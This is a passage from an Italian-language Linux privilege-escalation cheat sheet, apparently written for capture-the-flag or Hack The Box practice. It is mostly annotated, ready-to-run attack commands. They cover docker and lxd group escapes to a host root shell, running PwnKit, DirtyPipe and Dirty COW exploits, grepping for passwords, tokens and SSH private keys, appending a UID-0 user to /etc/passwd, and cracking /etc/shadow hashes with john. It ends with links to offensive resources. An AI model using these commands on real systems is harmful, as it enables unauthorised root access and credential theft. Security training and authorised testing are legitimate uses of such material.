### 13.5 Docker / LXD / Containers
Escape e abuso di appartenenza ai gruppi docker/lxd:
```bash
# 1. Gruppo docker — monta il filesystem host e diventa root
#> Appartenere al gruppo docker = root: monti l'intero filesystem host nel container e fai chroot come root
#- -v /:/mnt : monta la root dell'host in /mnt; --rm rimuove il container all'uscita; -it interattivo
#- chroot /mnt sh : usa il filesystem host come root e apre una shell (sei root sull'host)
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# 2. Gruppo docker — immagine locale qualsiasi
#> Stessa tecnica quando non c'è internet: riusa un'immagine già presente invece di scaricare alpine
#- $(docker images -q | head -1) : usa l'ID della prima immagine già presente in locale
docker run -v /:/mnt --rm -it $(docker images -q | head -1) chroot /mnt sh

# 3. Gruppo lxd/lxc — monta root host in un container privilegiato
#> Nel gruppo lxd: avvii un container privilegiato con il disco host montato dentro e lo modifichi come root
#- lxc init ... -c security.privileged=true : crea un container privilegiato (senza isolamento UID)
#- config device add ... source=/ path=/mnt/root recursive=true : monta la root dell'host nel container
lxc image import ./alpine.tar.gz --alias privesc
lxc init privesc r00t -c security.privileged=true
lxc config device add r00t host-root disk source=/ path=/mnt/root recursive=true
lxc start r00t && lxc exec r00t /bin/sh   # /mnt/root = filesystem host

# 4. Container con capability pericolose o montaggi — leggi /proc host
```

### 13.6 Kernel & CVE Noti
Exploit kernel/local root frequenti su macchine datate:
```bash
# 1. PwnKit — polkit pkexec (CVE-2021-4034), one-shot universale
#> Bug in pkexec presente per anni in quasi tutte le distro: root affidabile se la patch non è stata applicata
#- ./PwnKit : esegue l'exploit compilato; in alternativa compila il sorgente con gcc e lancialo
./PwnKit   # oppure gcc exploit e lancia

# 2. DirtyPipe (CVE-2022-0847) — kernel 5.8–5.16, sovrascrive file read-only
#> Falla del kernel che permette di scrivere su file di sola lettura: la usi per diventare root (es. su /etc/passwd)
#- ./dirtypipe /etc/passwd : l'exploit sovrascrive il file di sola lettura indicato (qui inietta un utente root)
./dirtypipe /etc/passwd   # inietta utente root senza password

# 3. Dirty COW (CVE-2016-5195) — kernel vecchi, race condition COW
#> Classico su kernel datati: una race condition nel copy-on-write permette di sovrascrivere file root
#- gcc -pthread ... -lcrypt : compila con supporto thread (race) e libreria crypt; poi ./dc esegue l'exploit
gcc -pthread dirtycow.c -o dc -lcrypt && ./dc

# 4. Verifica versione kernel e cerca exploit
#> Prima di tutto: leggi la versione esatta del kernel e cerca se esiste un exploit locale pronto
#- uname -a : stampa versione e architettura del kernel
#- searchsploit linux kernel <ver> : cerca exploit per quella versione di kernel (cut estrae il numero)
uname -a; searchsploit linux kernel $(uname -r | cut -d- -f1)

# 5. Enumerazione automatica (conferma il vettore prima di sparare exploit)
#> LinPEAS evidenzia in automatico tutti i vettori di privesc: usalo per scegliere, non sparare exploit a caso
#- ./linpeas.sh | tee linpeas.txt : esegue LinPEAS mostrando l'output e salvandone una copia su file
./linpeas.sh | tee linpeas.txt
```

### 13.7 Credential Hunting & Writable /etc/passwd
Caccia a credenziali locali ed escalation via file di sistema scrivibili:
```bash
# 1. Grep ricorsivo di password nei file di config e history
#> Le credenziali riusate sono la privesc più comune: cerca password in config, sorgenti e history di shell
#- grep -r : ricorsivo; -i case-insensitive; -E regex estesa con le parole chiave dei segreti
#- cat ~/.bash_history ~/.*_history : legge le history delle shell (a volte contengono password)
grep -riE 'password|passwd|secret|api_key|token' /var/www /home /opt /etc 2>/dev/null
cat ~/.bash_history ~/.*_history 2>/dev/null

# 2. Chiavi SSH private lasciate in giro
#> Una chiave privata trovata ti fa entrare come un altro utente (magari root) via SSH senza password
#- find / -name 'id_rsa*' -o -name 'id_ed25519*' : cerca i tipici nomi di chiavi private SSH (-o = OR)
find / -name 'id_rsa*' -o -name 'id_ed25519*' 2>/dev/null

# 3. /etc/passwd scrivibile — aggiungi utente root con password nota
#> Se /etc/passwd è scrivibile, aggiungi un utente con UID 0 e password nota: diventi root con un `su`
#- openssl passwd -1 -salt htb : genera un hash MD5-crypt (compatibile con /etc/passwd) con salt fisso
#- echo '...:0:0:...' >> /etc/passwd : aggiunge una riga utente con UID/GID 0 (equivalente a root)
openssl passwd -1 -salt htb Password123   # genera hash
echo 'hacker:<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd && su hacker

# 4. /etc/shadow leggibile — estrai e cracka l'hash di root
#> Se riesci a leggere /etc/shadow, unisci passwd+shadow e cracka offline l'hash di root con rockyou
#- unshadow /etc/passwd /etc/shadow : unisce i due file nel formato che john sa craccare
#- john --wordlist=<file> : cracca l'hash risultante con la wordlist
cat /etc/shadow; unshadow /etc/passwd /etc/shadow > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

---

## 🔗 Risorse Esterne Fondamentali

- 🐚 **Reverse Shell Generator**: [RevShells](https://www.revshells.com/)
- 🛠️ **SUID & Sudo Exploits**: [GTFOBins](https://gtfobins.github.io/)
- 📚 **Metodologia Approfondita Linux**: [HackTricks Linux](https://book.hacktricks.xyz/linux-hardening/privilege-escalation)
- 💉 **Payload Web & Injection**: [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- 🔍 **Ricerca Exploit & PoC**: [Exploit-DB](https://www.exploit-db.com/)
- 🧙‍♂️ **Decodifiche & Crypto**: [CyberChef](https://gchq.github.io/CyberChef/)
